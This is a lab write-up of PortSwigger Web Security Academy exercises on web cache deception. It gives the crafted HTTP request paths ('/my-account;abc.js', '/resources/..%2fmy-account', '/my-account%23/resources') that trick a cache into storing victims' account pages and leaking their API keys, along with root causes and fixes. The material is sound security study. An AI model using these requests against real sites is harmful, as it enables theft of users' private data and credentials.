# Web Cache Deception - PortSwigger Web Security Academy

![Web Cache Deception](images/overview/web-cache-deception.png)

﷽

## Concept

Web Cache Deception causes a cache to store user-specific responses (account pages, API keys) by making the URL look like a static resource (`.js`, `.css`, `.svg`). The cache keys on URL path/extension, stores the personalized response. Attacker retrieves cached victim data. Root cause: mismatch between app path handling (ignores suffix, serves dynamic page) and cache classification (treats as static, cacheable). Fix: don't cache responses with `Set-Cookie`/sensitive content, disable caching for dynamic endpoints, return `404` for malformed paths.

---

<details>
<summary>1. Path mapping exploitation</summary>

**Screenshots:**

![Baseline my-account wiener API key](images/01-path-mapping-exploitation/01-baseline-my-account-wiener-api-key.png)
![Path mapping request my-account abc.js](images/01-path-mapping-exploitation/02-path-mapping-request-my-account-abc-js.png)
![Path mapping response cacheable](images/01-path-mapping-exploitation/03-path-mapping-response-cacheable.png)
![Exploit server redirect my-account abc.js](images/01-path-mapping-exploitation/04-exploit-server-redirect-my-account-abc-js.png)
![Access log victim visit](images/01-path-mapping-exploitation/05-access-log-victim-visit.png)
![Leaked carlos my-account unauthenticated](images/01-path-mapping-exploitation/06-leaked-carlos-my-account-unauthenticated.png)

App serves `/my-account` (dynamic) at `/my-account/abc.js` (looks static). Response: `200 OK`, contains API key, headers `cache-control: max-age=30`, `x-cache: miss`.

**Exploit:**

```
1. Attacker visits /my-account/abc.js → cache miss, stores wiener's account
2. Exploit server redirects victim to /my-account/abc.js → cache populated with victim's account
3. Attacker requests /my-account/abc.js → x-cache: hit, gets victim's API key
```

Victim API key leaked: `k394AIQbAwGJ200T2SFLQO1yYpSaTui7`.

Root cause: App ignores `/abc.js` suffix, serves account page; cache sees `.js` extension, caches response.

</details>

---

<details>
<summary>2. Path delimiter exploitation</summary>

**Screenshots:**

![Baseline my-account wiener API key](images/02-path-delimiter-exploitation/01-baseline-my-account-wiener-api-key.png)
![Subpath test request my-account abc 404](images/02-path-delimiter-exploitation/02-subpath-test-request-my-account-abc-404.png)
![Subpath test response my-account abc not found](images/02-path-delimiter-exploitation/03-subpath-test-response-my-account-abc-not-found.png)
![Python output delimiters 200](images/02-path-delimiter-exploitation/04-python-output-delimiters-200.png)
![Delimiter test request my-account semicolon abc.js](images/02-path-delimiter-exploitation/05-delimiter-test-request-my-account-semicolon-abc-js.png)
![Delimiter test response cacheable semicolon abc.js](images/02-path-delimiter-exploitation/06-delimiter-test-response-cacheable-semicolon-abc-js.png)
![Exploit server redirect my-account semicolon abc.js](images/02-path-delimiter-exploitation/07-exploit-server-redirect-my-account-semicolon-abc-js.png)
![Access log victim visit](images/02-path-delimiter-exploitation/08-access-log-victim-visit.png)
![Leaked carlos my-account unauthenticated](images/02-path-delimiter-exploitation/09-leaked-carlos-my-account-unauthenticated.png)

App treats `;` as path delimiter: `/my-account;abc.js` → serves account page (`200 OK`, cacheable). Subpath `/my-account/abc` returns `404`. Delimiter test script confirms `;` produces `200`.

**Exploit:**

```
GET /my-account;abc.js HTTP/2
Host: <target>.web-security-academy.net
```

Response: `cache-control: max-age=30`, `x-cache: miss`. Exploit server redirects victim to `/my-account;abc.js`. Attacker retrieves cached victim API key: `CMUJSMDdtFoRzyo0rl9QuStvpLvBy5hJ`.

Root cause: App normalizes `;` as delimiter, serves dynamic page; cache doesn't normalize, treats full path as static.

</details>

---

<details>
<summary>3. Origin server normalization</summary>

**Screenshots:**

![Login wiener form](images/03-origin-server-normalization/01-login-wiener-form.png)
![Baseline my-account wiener API key](images/03-origin-server-normalization/02-baseline-my-account-wiener-api-key.png)
![Home page and mitmproxy flows overview](images/03-origin-server-normalization/03-home-page-and-mitmproxy-flows-overview.png)
![Static request resources images blog.svg](images/03-origin-server-normalization/04-static-request-resources-images-blog-svg.png)
![Static response blog.svg cacheable](images/03-origin-server-normalization/05-static-response-blog-svg-cacheable.png)
![Prefix test request imoon07 resources blog.svg 404](images/03-origin-server-normalization/06-prefix-test-request-imoon07-resources-blog-svg-404.png)
![Prefix test response 404 not found](images/03-origin-server-normalization/07-prefix-test-response-404-not-found.png)
![Normalization test request imoon07 dotdot encoded resources blog.svg](images/03-origin-server-normalization/08-normalization-test-request-imoon07-dotdot-encoded-resources-blog-svg.png)
![Normalization test response blog.svg 200](images/03-origin-server-normalization/09-normalization-test-response-blog-svg-200.png)
![Inverted payload request resources dotdot slash encoded my-account](images/03-origin-server-normalization/10-inverted-payload-request-resources-dotdot-slash-encoded-my-account.png)
![Inverted payload response cacheable](images/03-origin-server-normalization/11-inverted-payload-response-cacheable.png)
![Mitmproxy edit request menu](images/03-origin-server-normalization/12-mitmproxy-edit-request-menu.png)
![Mitmproxy edit cookies wiener session](images/03-origin-server-normalization/13-mitmproxy-edit-cookies-wiener-session.png)
![Mitmproxy edit cookies session removed](images/03-origin-server-normalization/14-mitmproxy-edit-cookies-session-removed.png)
![Unauthenticated request resources dotdot slash encoded my-account 302](images/03-origin-server-normalization/15-unauthenticated-request-resources-dotdot-slash-encoded-my-account-302.png)
![Unauthenticated response 302 login cacheable](images/03-origin-server-normalization/16-unauthenticated-response-302-login-cacheable.png)
![Exploit server redirect resources dotdot encoded my-account](images/03-origin-server-normalization/17-exploit-server-redirect-resources-dotdot-encoded-my-account.png)
![Access log victim visit](images/03-origin-server-normalization/18-access-log-victim-visit.png)
![Retrieve request resources dotdot encoded my-account](images/03-origin-server-normalization/19-retrieve-request-resources-dotdot-encoded-my-account.png)
![Retrieve response x-cache hit](images/03-origin-server-normalization/20-retrieve-response-x-cache-hit.png)
![Retrieve response body carlos API key](images/03-origin-server-normalization/21-retrieve-response-body-carlos-api-key.png)
![Leaked carlos my-account browser](images/03-origin-server-normalization/22-leaked-carlos-my-account-browser.png)

Origin server normalizes path traversal: `/resources/..%2fmy-account` → resolves to `/my-account` (`200 OK`, API key). Prefix test `/imoon07/resources/images/blog.svg` returns `404`, but dotdot-encoded `/resources/..%2fmy-account` returns `200`. Response cacheable.

**Exploit:**

```
# Normalized path
GET /resources/..%2fmy-account HTTP/2
Host: <target>.web-security-academy.net
# 200 OK, API key, cacheable

# Unauthenticated → 302 to /login, also cached
GET /resources/..%2fmy-account HTTP/2
Host: <target>.web-security-academy.net
# 302 Found, Location: /login, cacheable

# Exploit server redirects victim
# Attacker retrieves cached response
GET /resources/..%2fmy-account HTTP/2
# x-cache: hit, carlos API key: ATLSZWBSIIVAz4Sr3jCeYbGZCESqwuni
```

Root cause: Origin server normalizes `..%2f` to `/`, serves account page; cache keys on raw URL, caches dynamic response.

</details>

---

<details>
<summary>4. Cache server normalization</summary>

**Screenshots:**

![Login wiener form](images/04-cache-server-normalization/01-login-wiener-form.png)
![Baseline wiener API key](images/04-cache-server-normalization/02-baseline-wiener-api-key.png)
![Flow resources header css 200](images/04-cache-server-normalization/03-flow-resources-header-css-200.png)
![Flow response cacheable miss](images/04-cache-server-normalization/04-flow-response-cacheable-miss.png)
![Delimiter hash request my-account#resources](images/04-cache-server-normalization/05-delimiter-hash-request-my-account-hash-resources.png)
![Delimiter hash response cacheable miss](images/04-cache-server-normalization/06-delimiter-hash-response-cacheable-miss.png)
![Delimiter question mark request my-account?resources](images/04-cache-server-normalization/07-delimiter-question-mark-request-my-account-question-resources.png)
![Delimiter question mark response](images/04-cache-server-normalization/08-delimiter-question-mark-response.png)
![Delimiter hash encoded request my-account%23resources](images/04-cache-server-normalization/09-delimiter-hash-encoded-request-my-account-23-resources.png)
![Delimiter question mark encoded request my-account%3fresources](images/04-cache-server-normalization/10-delimiter-question-mark-encoded-request-my-account-3f-resources.png)
![Delimiter question mark encoded response](images/04-cache-server-normalization/11-delimiter-question-mark-encoded-response.png)
![Repeater my-account#resources set-cookie](images/04-cache-server-normalization/12-repeater-my-account-23-resources-set-cookie.png)
![Terminal decode # resources](images/04-cache-server-normalization/13-terminal-decode-23-resources.png)
![Delimiter hash encoded response 302 login](images/04-cache-server-normalization/14-delimiter-hash-encoded-response-302-login.png)
![Delimiter hash encoded response 302 headers](images/04-cache-server-normalization/15-delimiter-hash-encoded-response-302-headers.png)
![Exploit server body script redirect](images/04-cache-server-normalization/16-exploit-server-body-script-redirect.png)
![Baseline wiener API key 2](images/04-cache-server-normalization/17-baseline-wiener-api-key-2.png)
![Terminal unquote command](images/04-cache-server-normalization/18-terminal-unquote-command.png)
![Exploit delivery request my-account%23resources 200](images/04-cache-server-normalization/19-exploit-delivery-request-my-account-23-resources-200.png)
![Exploit delivery response cacheable miss](images/04-cache-server-normalization/20-exploit-delivery-response-cacheable-miss.png)
![Exploit delivery response body](images/04-cache-server-normalization/21-exploit-delivery-response-body.png)
![Exploit delivery flow overview](images/04-cache-server-normalization/22-exploit-delivery-flow-overview.png)
![Blank exploit server view](images/04-cache-server-normalization/23-blank-exploit-server-view.png)
![Unauthenticated request 302 login](images/04-cache-server-normalization/24-unauthenticated-request-302-login.png)
![Unauthenticated response 302 headers](images/04-cache-server-normalization/25-unauthenticated-response-302-headers.png)
![Retrieved carlos API key leaked](images/04-cache-server-normalization/26-retrieved-carlos-api-key-leaked.png)
![Access log victim and attacker](images/04-cache-server-normalization/27-access-log-victim-and-attacker.png)
![Terminal identify path delimiters output](images/04-cache-server-normalization/28-terminal-identify-path-delimiters-output.png)

Cache server normalizes delimiters (`#`, `?`) in path. `/my-account%23/resources` (URL-encoded `#`) → cache normalizes to `/my-account/resources`, serves account page (`200 OK`, cacheable). Unauthenticated → `302` to `/login`, also cached.

**Exploit:**

```
# Cache normalizes %23 (#) → serves /my-account
GET /my-account%23/resources HTTP/2
Host: <target>.web-security-academy.net
# 200 OK, API key, cacheable

# Unauthenticated
GET /my-account%23/resources HTTP/2
# 302 Found, Location: /login, cacheable

# Exploit server redirects victim
# Attacker retrieves
GET /my-account%23/resources HTTP/2
# x-cache: hit, carlos API key: AtSWz2bntQokENABpbP7s2hCyKzoX0rD
```

Root cause: Cache server decodes/normalizes delimiters (`%23`→`#`, `%3f`→`?`) before keying, treats as static resource; app serves dynamic page.

</details>

---

<details>
<summary>5. Exploiting exact-match cache rules for web cache deception</summary>

**Screenshots:**

*No screenshots available yet for this section, maybe next time*

</details>